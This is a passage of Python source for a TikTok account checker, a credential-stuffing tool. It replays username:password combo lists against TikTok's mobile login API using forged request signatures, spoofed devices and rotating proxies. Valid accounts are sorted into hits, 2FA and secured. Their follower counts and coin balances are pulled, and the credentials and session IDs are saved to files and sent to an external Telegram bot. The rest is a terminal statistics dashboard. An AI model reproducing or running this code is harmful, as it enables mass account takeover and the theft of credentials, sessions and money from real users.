                'ac2': "wifi5g",
                'uoo': "0",
                'op_region': "AE",
                'build_number': "28.6.5",
                'region': "AE",
                'ts': str(current_time),
                'iid': iid,
                'device_id': device_id,
                'openudid': openudid,
                'support_webview': "1",
                'cronet_version': "d23bd114_2023-01-13",
                'ttnet_version': "4.1.120.12-tiktok",
                'use_store_region_cookie': "1",
                'app_version': "28.6.5",
            }

            payload3 = {
                'mix_mode': "1",
                'password': SignerPy.xor(password),
                'pseudo_id': pseudo_id,
                'challenge_type': "3",
                'action': "5",
                'passport_ticket': passport_ticket2,
                'skip_handler': "error_handler",
                'fixed_mix_mode': "1"
            }

            params3_str = urllib.parse.urlencode(params3)
            payload3_str = urllib.parse.urlencode(payload3)
            m3 = sign(params=params3_str, payload=payload3_str, sec_device_id="AadCFwpTyztA5j9LAadCFwpTyztA5j9L", cookie=None, aid=1233)

            headers3 = {
                'User-Agent': f"com.zhiliaoapp.musically/2022806050 (Linux; U; Android {os_ver}; ar; {device_type}; Build/TP1A.220624.014; Cronet/TTNetVersion:d23bd114 2023-01-13 QuicVersion:5f23035d 2022-11-23)",
                'Accept': "application/json, text/plain, */*",
                'x-ss-req-ticket': str(current_time * 1000 + 260),
                'tt-ticket-guard-version': "3",
                'passport-sdk-settings': "x-tt-token",
                'passport-sdk-sign': "x-tt-token",
                'sdk-version': "2",
                'x-tt-dm-status': "login=0;ct=1;rt=6",
                'x-tt-dataflow-id': "671088658",
                'passport-sdk-version': "19",
                'x-vc-bdturing-sdk-version': "2.3.8.i18n",
                'tt-device-guard-iteration-version': "1",
                'x-ss-stub': m3['x-ss-stub'],
                'x-tt-request-tag': "s=-1;p=0",
                'rpc-persist-pyxis-policy-v-tnc': "1",
                'x-ss-dp': "1233",
                'x-argus': m3['x-argus'],
                'x-gorgon': m3['x-gorgon'],
                'x-khronos': m3['x-khronos'],
                'x-ladon': m3['x-ladon'],
            }

            response3 = self.make_secure_request("POST", url3, params=params3, data=payload3, headers=headers3)
            self.save_response("step3_authenticate", url3, response3)
            if not response3:
                self.stats.idk += 1
                self.stats.checked += 1
                return None

            url4 = f"https://{HOST}/passport/user/login_by_passport_ticket/"

            params4 = {
                'request_tag_from': "h5",
                'passport_ticket': passport_ticket,
                'device_platform': "android",
                'os': "android",
                'ssmix': "a",
                '_rticket': str(current_time * 1000 + 551),
                'cdid': cdid,
                'channel': "googleplay",
                'aid': "1233",
                'app_name': "musical_ly",
                'version_code': "280605",
                'version_name': "28.6.5",
                'manifest_version_code': "2022806050",
                'update_version_code': "2022806050",
                'ab_version': "28.6.5",
                'resolution': "720*1465",
                'dpi': "300",
                'device_type': device_type,
                'device_brand': device_brand,
                'language': "ar",
                'os_api': "33",
                'os_version': os_ver,
                'ac': "wifi",
                'is_pad': "0",
                'app_type': "normal",
                'sys_region': "AE",
                'last_install_time': str(current_time - 10000),
                'timezone_name': "Asia/Riyadh",
                'app_language': "ar",
                'timezone_offset': "10800",
                'host_abi': "arm64-v8a",
                'locale': "ar",
                'ac2': "wifi5g",
                'uoo': "0",
                'op_region': "AE",
                'build_number': "28.6.5",
                'region': "AE",
                'ts': str(current_time),
                'iid': iid,
                'device_id': device_id,
                'openudid': openudid,
                'support_webview': "1",
                'cronet_version': "d23bd114_2023-01-13",
                'ttnet_version': "4.1.120.12-tiktok",
                'use_store_region_cookie': "1",
                'app_version': "28.6.5",
            }

            params4_str = urllib.parse.urlencode(params4)
            m4 = sign(params=params4_str, payload="", sec_device_id="AadCFwpTyztA5j9LAadCFwpTyztA5j9L", cookie=None, aid=1233)

            headers4 = {
                'User-Agent': f"com.zhiliaoapp.musically/2022806050 (Linux; U; Android {os_ver}; ar; {device_type}; Build/TP1A.220624.014; Cronet/TTNetVersion:d23bd114 2023-01-13 QuicVersion:5f23035d 2022-11-23)",
                'Accept': "application/json, text/plain, */*",
                'content-length': "0",
                'tt-ticket-guard-public-key': "BNu+h7fjMlSEgKP9bTVnS1B/dfbVI6zMfF0qC1WogX3GxXEWX9UtmxjLV+C1mzdKaIK4gGXbGwV8OLFQQ3aKxyQ=",
                'tt-ticket-guard-iteration-version': "0",
                'x-ss-req-ticket': str(current_time * 1000 + 559),
                'tt-ticket-guard-version': "3",
                'passport-sdk-settings': "x-tt-token",
                'passport-sdk-sign': "x-tt-token",
                'sdk-version': "2",
                'x-tt-dm-status': "login=0;ct=1;rt=6",
                'x-tt-dataflow-id': "671088658",
                'passport-sdk-version': "19",
                'x-vc-bdturing-sdk-version': "2.3.8.i18n",
                'tt-device-guard-iteration-version': "1",
                'content-type': "application/x-www-form-urlencoded",
                'x-ss-stub': m4['x-ss-stub'],
                'x-tt-request-tag': "s=-1;p=0;ir-cnt=1;ir-nerr=-358;ir-qerr=25",
                'rpc-persist-pyxis-policy-v-tnc': "1",
                'x-tt-ttnet-origin-host': HOST,
                'x-ss-dp': "1233",
                'x-tt-trace-id': f"00-{int(current_time * 1000000):x}",
                'x-argus': m4['x-argus'],
                'x-gorgon': m4['x-gorgon'],
                'x-khronos': m4['x-khronos'],
                'x-ladon': m4['x-ladon'],
                'Cookie': "sessionid="
            }

            response4 = self.make_secure_request("POST", url4, params=params4, headers=headers4)
            self.save_response("step4_final_login", url4, response4)
            if not response4:
                self.stats.idk += 1
                self.stats.checked += 1
                return None

            json_response = response4.json()

            if "data" in json_response and "session_key" in json_response.get("data", {}):
                self.stats.hits += 1
                self.stats.checked += 1
                username = json_response["data"].get("username", username_or_email)
                sessionid = response4.cookies.get_dict().get("sessionid")
                account_info = self.account_info(username)
                nate_money = self.coin_number(sessionid)
                coins = nate_money["coins"]
                money = nate_money["money"]
                self.stats.coins += coins
                self.stats.money += money
                self.stats.update_followers_range(account_info["followers"])
                self.stats.update_level_range(account_info["level"])
                self.stats.update_likes_stats(account_info["likes"])
                self.stats.update_verified(account_info.get("verified", False))
                self.stats.update_coins_stats(coins, money)
                msg = self.get_hit_message(account_info, username_or_email, password, coins, money)
                info = f"hit | {username_or_email}:{password} | followers : {account_info['followers']} | likes : {account_info['likes']} | level : {account_info['level']} | {sessionid} | coins : {coins} : ${money:.2f}"
                try:
                    requests.get(f"{self.telegram}{self.bot_token}/sendMessage?chat_id={self.chat_id}&text={msg}", timeout=5)
                except:
                    pass
                with open("results/hits.txt", "a", encoding="utf-8") as f:
                    f.write(f"{info}\n")
                return None

            elif "2-step" in response4.text:
                self.stats.tofa += 1
                self.stats.checked += 1
                account_info = self.account_info(username_or_email)
                self.stats.update_followers_range(account_info["followers"])
                self.stats.update_level_range(account_info["level"])
                self.stats.update_likes_stats(account_info["likes"])
                msg = self.get_2fa_message(account_info, username_or_email, password)
                info = f"2fa | {username_or_email}:{password} | followers : {account_info['followers']} | likes : {account_info['likes']} | level : {account_info['level']}"
                with open("results/2fa.txt", "a", encoding="utf-8") as f:
                    f.write(f"{info}\n")
                try:
                    requests.get(f"{self.telegram}{self.bot_token}/sendMessage?chat_id={self.chat_id}&text={msg}", timeout=5)
                except:
                    pass
                return None

            elif "verify_ticket" in response4.text:
                self.stats.secured += 1
                self.stats.checked += 1
                account_info = self.account_info(username_or_email)
                self.stats.update_followers_range(account_info["followers"])
                self.stats.update_level_range(account_info["level"])
                self.stats.update_likes_stats(account_info["likes"])
                msg = self.get_secured_message(account_info, username_or_email, password)
                info = f"secured | {username_or_email}:{password} | followers : {account_info['followers']} | likes : {account_info['likes']} | level : {account_info['level']}"
                with open("results/secured.txt", "a", encoding="utf-8") as f:
                    f.write(f"{info}\n")
                try:
                    requests.get(f"{self.telegram}{self.bot_token}/sendMessage?chat_id={self.chat_id}&text={msg}", timeout=5)
                except:
                    pass
                return None

            elif "Username or password doesn't match" in response4.text:
                self.stats.bad += 1
                self.stats.checked += 1
                return None

            elif "verify_center_decision_conf" in response4.text:
                self.stats.captcha_3D += 1
                self.stats.checked += 1
                with open("results/3d_captcha.txt", "a") as f:
                    f.write(f"{username_or_email}:{password}\n")
                return None

            elif "Maximum number of attempts reached" in response4.text:
                self.stats.retry += 1
                time.sleep(5)
                return None

            else:
                self.stats.idk += 1
                self.stats.checked += 1
                return None

        except:
            return None

    def format_time(self, seconds):
        h = int(seconds // 3600)
        m = int((seconds % 3600) // 60)
        s = int(seconds % 60)
        return f"{h:02d}:{m:02d}:{s:02d}"

    def strip_ansi(self, text):
        return re.sub(r'\x1b\[[0-9;]*m', '', str(text))

    def visible_len(self, text):
        return len(self.strip_ansi(text))

    def pad_right(self, text, width):
        vlen = self.visible_len(text)
        pad = max(0, width - vlen)
        return text + ' ' * pad

    def center_text(self, text, width):
        vlen = self.visible_len(text)
        total_pad = max(0, width - vlen)
        left = total_pad // 2
        right = total_pad - left
        return ' ' * left + text + ' ' * right

    def make_bar(self, value, max_val, width=15):
        if max_val <= 0:
            return Fore.LIGHTBLACK_EX + "\u2591" * width + Style.RESET_ALL
        filled = min(int(width * value / max_val), width)
        empty = width - filled
        return Fore.CYAN + "\u2588" * filled + Fore.LIGHTBLACK_EX + "\u2591" * empty + Style.RESET_ALL

    def make_progress_bar(self, pct, width=30):
        filled = min(int(width * pct / 100), width)
        empty = width - filled
        if pct >= 100:
            color = Fore.GREEN
        elif pct >= 50:
            color = Fore.YELLOW
        else:
            color = Fore.CYAN
        return color + "\u2588" * filled + Fore.LIGHTBLACK_EX + "\u2591" * empty + Style.RESET_ALL

    def print_line(self, content, iw, vl):
        print(f"{vl}{self.pad_right(content, iw)}{vl}")

    def print_center(self, content, iw, vl):
        print(f"{vl}{self.center_text(content, iw)}{vl}")

    def display_stats(self):
        while self.running:
            try:
                clear()
                w = shutil.get_terminal_size((50, 20)).columns
                w = max(38, min(w, 120))
                iw = w - 2
                s = self.stats
                elapsed = s.get_elapsed()
                speed = s.get_speed()
                eta = s.get_eta()
                progress = s.get_progress_pct()
                hit_pct = s.get_pct(s.hits)
                sec_pct = s.get_pct(s.secured)
                tfa_pct = s.get_pct(s.tofa)
                bad_pct = s.get_pct(s.bad)
                idk_pct = s.get_pct(s.idk)
                cap_pct = s.get_pct(s.captcha_3D)
                good_total = s.hits + s.secured + s.tofa
                good_pct = s.get_pct(good_total)
                active_proxies = self.proxy_manager.get_active_count()
                bad_proxies_count = self.proxy_manager.get_bad_count()

                C = Fore.CYAN
                G = Fore.GREEN
                R = Fore.RED
                Y = Fore.YELLOW
                M = Fore.MAGENTA
                W = Fore.WHITE
                D = Fore.LIGHTBLACK_EX
                LG = Fore.LIGHTGREEN_EX
                LY = Fore.LIGHTYELLOW_EX
                LC = Fore.LIGHTCYAN_EX
                LM = Fore.LIGHTMAGENTA_EX
                RS = Style.RESET_ALL
                BR = Style.BRIGHT

                border_top = f"{C}\u2554{'\u2550' * iw}\u2557{RS}"
                border_mid = f"{C}\u2560{'\u2550' * iw}\u2563{RS}"
                border_bot = f"{C}\u255a{'\u2550' * iw}\u255d{RS}"
                vl = f"{C}\u2551{RS}"

                print()
                print(border_top)
                self.print_center(f"{BR}{LC}TAB - TikTok Account Checker{RS}", iw, vl)
                self.print_center(f"{D}Dev: {W}{BR}{self.your_username}{RS}", iw, vl)
                print(border_mid)

                bar_w = max(8, iw - 22)
                bar = self.make_progress_bar(progress, bar_w)
                self.print_line(f" {Y}{BR}PROGRESS{RS}", iw, vl)
                self.print_line(f" [{bar}] {W}{BR}{progress:.1f}%{RS} {D}({s.checked}/{s.lines}){RS}", iw, vl)
                self.print_line(f" {D}Speed:{RS} {W}{speed:.1f}/s{RS} {D}|{RS} {D}Elapsed:{RS} {W}{self.format_time(elapsed)}{RS} {D}|{RS} {D}ETA:{RS} {W}{self.format_time(eta)}{RS}", iw, vl)
                print(border_mid)

                self.print_line(f" {Y}{BR}RESULTS{RS}", iw, vl)
                self.print_line(f" {G}{BR}>> Hit's{RS}       {D}|{RS} {G}{BR}{s.hits:<8}{RS} {D}|{RS} {G}{hit_pct:>6.2f}%{RS}", iw, vl)
                self.print_line(f" {C}{BR}>> Secured{RS}     {D}|{RS} {C}{BR}{s.secured:<8}{RS} {D}|{RS} {C}{sec_pct:>6.2f}%{RS}", iw, vl)
                self.print_line(f" {Y}{BR}>> 2FA{RS}         {D}|{RS} {Y}{BR}{s.tofa:<8}{RS} {D}|{RS} {Y}{tfa_pct:>6.2f}%{RS}", iw, vl)
                self.print_line(f" {R}{BR}>> Bad's{RS}       {D}|{RS} {R}{BR}{s.bad:<8}{RS} {D}|{RS} {R}{bad_pct:>6.2f}%{RS}", iw, vl)
                self.print_line(f" {D}>> Unknown{RS}     {D}|{RS} {D}{s.idk:<8}{RS} {D}|{RS} {D}{idk_pct:>6.2f}%{RS}", iw, vl)
                self.print_line(f" {M}>> Captcha 3D{RS}  {D}|{RS} {M}{s.captcha_3D:<8}{RS} {D}|{RS} {M}{cap_pct:>6.2f}%{RS}", iw, vl)
                self.print_line(f" {LY}>> Retry{RS}       {D}|{RS} {LY}{s.retry:<8}{RS}", iw, vl)
                self.print_line(f" {D}{'\u2500' * (iw - 2)}{RS}", iw, vl)
                self.print_line(f" {LG}{BR}>> Good Total{RS}  {D}|{RS} {LG}{BR}{good_total:<8}{RS} {D}|{RS} {LG}{good_pct:>6.2f}%{RS}", iw, vl)
                print(border_mid)

                dist_bar_w = max(5, iw - 30)
                f_values = list(s.followers_ranges.values())
                f_max = max(f_values) if f_values else 1
                f_total = sum(f_values)
                self.print_line(f" {Y}{BR}FOLLOWERS{RS}", iw, vl)
                for label, count in s.followers_ranges.items():
                    f_pct = (count / f_total * 100) if f_total > 0 else 0.0
                    bar = self.make_bar(count, f_max, min(dist_bar_w, 12))
                    self.print_line(f" {W}{label:>12}{RS} {bar} {C}{count:<5}{RS} {D}{f_pct:>5.1f}%{RS}", iw, vl)
                print(border_mid)

                l_values = list(s.levels_ranges.values())
                l_max = max(l_values) if l_values else 1
                l_total = sum(l_values)
                self.print_line(f" {Y}{BR}LEVELS{RS}", iw, vl)
                for label, count in s.levels_ranges.items():
                    l_pct = (count / l_total * 100) if l_total > 0 else 0.0
                    bar = self.make_bar(count, l_max, min(dist_bar_w, 15))
                    self.print_line(f" {W}Lv {label:>5}{RS}  {bar} {C}{count:<5}{RS} {D}{l_pct:>5.1f}%{RS}", iw, vl)
                print(border_mid)

                p_values = list(s.password_lengths.values())
                p_max = max(p_values) if p_values else 1
                p_total = sum(p_values)
                self.print_line(f" {Y}{BR}PASSWORD LENGTH{RS}", iw, vl)
                for label, count in s.password_lengths.items():
                    p_pct = (count / p_total * 100) if p_total > 0 else 0.0
                    bar = self.make_bar(count, p_max, min(dist_bar_w, 15))
                    self.print_line(f" {W}{label:>5} chr{RS}  {bar} {C}{count:<5}{RS} {D}{p_pct:>5.1f}%{RS}", iw, vl)
                print(border_mid)

                self.print_line(f" {Y}{BR}SPECIAL{RS}", iw, vl)
                self.print_line(f" {LM}>> Verified{RS}    {D}|{RS} {LM}{BR}{s.verified_accounts}{RS}", iw, vl)
                self.print_line(f" {LY}>> With Coins{RS}  {D}|{RS} {LY}{BR}{s.accounts_with_coins}{RS}", iw, vl)
                self.print_line(f" {G}>> Total Coins{RS} {D}|{RS} {G}{BR}{s.coins}{RS}", iw, vl)
                self.print_line(f" {LG}>> Money{RS}       {D}|{RS} {LG}{BR}${s.money:.2f}{RS}", iw, vl)
                self.print_line(f" {LC}>> Likes +1M{RS}   {D}|{RS} {LC}{BR}{s.accounts_1m_likes}{RS}", iw, vl)
                print(border_mid)

                proxy_color = G if active_proxies > 0 else R
                self.print_line(f" {Y}{BR}PROXIES{RS}", iw, vl)
                self.print_line(f" {proxy_color}>> Active:{RS} {W}{BR}{active_proxies}{RS}  {D}|{RS}  {R}>> Bad:{RS} {W}{BR}{bad_proxies_count}{RS}", iw, vl)
                print(border_mid)

                self.print_center(f"{D}Programmer: {W}{BR}{self.your_username}{RS}  {D}|{RS}  {D}Ctrl+C to stop{RS}", iw, vl)
                print(border_bot)
                print()

                time.sleep(2)
            except:
                if not self.running:
                    break
                time.sleep(2)

    def proxy_update(self):
        while True:
            try:
                self.proxy_manager.load_proxies()
                time.sleep(30)
            except:
                time.sleep(60)

    def read_files(self):
        try:
            with open("/storage/emulated/0/تشيكر/combo.txt", "r", encoding="utf-8", errors="ignore") as f:
                for account in f.readlines():
                    if ":" in account.strip():
                        self.accounts.append(account.strip())
            with open("/storage/emulated/0/تشيكر/devices.txt", "r", encoding="utf-8") as f:
                self.devices = [line.strip() for line in f.readlines() if line.strip()]
            self.stats.lines = len(self.accounts)
        except Exception as e:
            print(f"Error reading files: {e}")
            exit("[-] combolist.txt or devices.txt not found")


if __name__ == "__main__":
    if not os.path.exists("results"):
        os.makedirs("results")
    try:
        tiktok()
    except KeyboardInterrupt:
        print(f"\n{Fore.YELLOW}Stopped.{Style.RESET_ALL}")
        exit(0)
